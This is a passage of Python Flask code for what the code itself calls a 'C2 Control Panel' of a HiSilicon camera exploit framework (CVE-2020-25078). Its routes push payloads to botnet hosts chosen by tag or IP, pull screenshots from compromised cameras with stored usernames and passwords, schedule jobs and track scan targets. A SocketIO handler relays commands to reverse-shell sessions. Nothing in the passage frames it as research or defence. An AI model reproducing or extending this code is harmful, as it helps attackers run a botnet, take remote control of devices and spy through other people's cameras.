@app.route('/api/botnet/health', methods=['POST'])
def api_botnet_health():
    from botnet import health_check
    data = request.get_json() or {}
    tag = data.get('tag')

    def _cb(evt, d):
        socketio.emit('botnet_event', {'type': evt, 'data': d})

    def run():
        health_check(tag=tag, callback=_cb)

    t = threading.Thread(target=run, daemon=True)
    t.start()
    return jsonify({'status': 'started'})

@app.route('/api/botnet/deploy', methods=['POST'])
def api_botnet_deploy():
    from botnet import deploy_payload
    data = request.get_json() or {}
    payload = data.get('payload', '')
    tag = data.get('tag')
    ips = data.get('ips')

    def _cb(evt, d):
        socketio.emit('botnet_event', {'type': evt, 'data': d})

    def run():
        results = deploy_payload(payload, tag=tag, ips=ips, callback=_cb)
        socketio.emit('botnet_deploy_done', {'total': len(results)})

    t = threading.Thread(target=run, daemon=True)
    t.start()
    return jsonify({'status': 'deploying', 'payload': payload[:100]})


# =====================================================================
#  INTEL ROUTES
# =====================================================================
@app.route('/api/intel/config', methods=['GET', 'POST'])
def api_intel_config():
    from intel import get_config, set_config
    if request.method == 'POST':
        data = request.get_json() or {}
        return jsonify(set_config(**data))
    return jsonify(get_config())

@app.route('/api/intel/abuseipdb', methods=['POST'])
def api_intel_abuseipdb():
    from intel import check_abuseipdb
    data = request.get_json() or {}
    return jsonify(check_abuseipdb(data.get('ip', ''), data.get('api_key')))

@app.route('/api/intel/screenshot', methods=['POST'])
def api_intel_screenshot():
    from intel import grab_screenshot
    data = request.get_json() or {}
    ip = data.get('ip', '')
    port = int(data.get('port', 80))
    cam = get_camera(ip)
    user = data.get('user') or (cam.get('username', '') if cam else '')
    pwd = data.get('password') or (cam.get('password', '') if cam else '')
    img = grab_screenshot(ip, port, username=user, password=pwd)
    if img:
        b64 = base64.b64encode(img).decode()
        return jsonify({'ok': True, 'image': f'data:image/jpeg;base64,{b64}',
                        'size': len(img)})
    return jsonify({'ok': False, 'error': 'no screenshot captured'})

@app.route('/api/intel/notify', methods=['POST'])
def api_intel_notify():
    from intel import notify
    data = request.get_json() or {}
    return jsonify(notify(data.get('event', 'test'),
                          data.get('data', {}),
                          data.get('channels')))


# =====================================================================
#  SCHEDULER ROUTES
# =====================================================================
@app.route('/api/scheduler/jobs', methods=['GET'])
def api_scheduler_jobs():
    from scheduler import get_jobs
    return jsonify(get_jobs())

@app.route('/api/scheduler/add', methods=['POST'])
def api_scheduler_add():
    from scheduler import add_job
    data = request.get_json() or {}
    name = data.get('name', 'job')
    func_path = data.get('func', '')
    args = data.get('args', [])
    trigger = data.get('trigger', 'interval')
    trigger_kw = {k: v for k, v in data.items()
                  if k in ('seconds', 'minutes', 'hours', 'day', 'hour', 'minute')}
    return jsonify(add_job(name, func_path, args, trigger, **trigger_kw))

@app.route('/api/scheduler/remove', methods=['POST'])
def api_scheduler_remove():
    from scheduler import remove_job
    data = request.get_json() or {}
    return jsonify({'removed': remove_job(data.get('id', ''))})


# =====================================================================
#  SCAN LOG / JOBS
# =====================================================================
@app.route('/api/scan_log')
def api_scan_log_route():
    module = request.args.get('module')
    target = request.args.get('target')
    limit = int(request.args.get('limit', 200))
    return jsonify(get_scan_log(module=module, target=target, limit=limit))

@app.route('/api/scan_jobs')
def api_scan_jobs():
    return jsonify(get_scan_jobs())

@app.route('/api/web_targets')
def api_web_targets():
    return jsonify(get_web_targets())


# =====================================================================
#  SOCKETIO: reverse shell interaction
# =====================================================================
@socketio.on('shell_send')
def handle_shell_send(data):
    from reverse_shell import get_listener
    port = int(data.get('listener_port', 0))
    sid = int(data.get('session_id', 0))
    cmd = data.get('data', '')
    lst = get_listener(port)
    if lst:
        lst.send(sid, cmd + '\n')


if __name__ == '__main__':
    init_db()
    # Start scheduler
    try:
        from scheduler import start_scheduler
        start_scheduler()
    except Exception:
        pass
    print('=' * 64)
    print('  C2 CONTROL PANEL - HiSilicon Exploit Framework')
    print('  CVE-2020-25078 | Dark Interface v2.0')
    print('=' * 64)
    port = int(os.environ.get('PORT', 5000))
    print(f'[*] C2 Panel: http://localhost:{port}')
    print(f'[*] API: http://localhost:{port}/api/cameras')
    print(f'[*] Scanning: POST http://localhost:{port}/api/scan/start')
    socketio.run(app, host='127.0.0.1', port=port, debug=False)
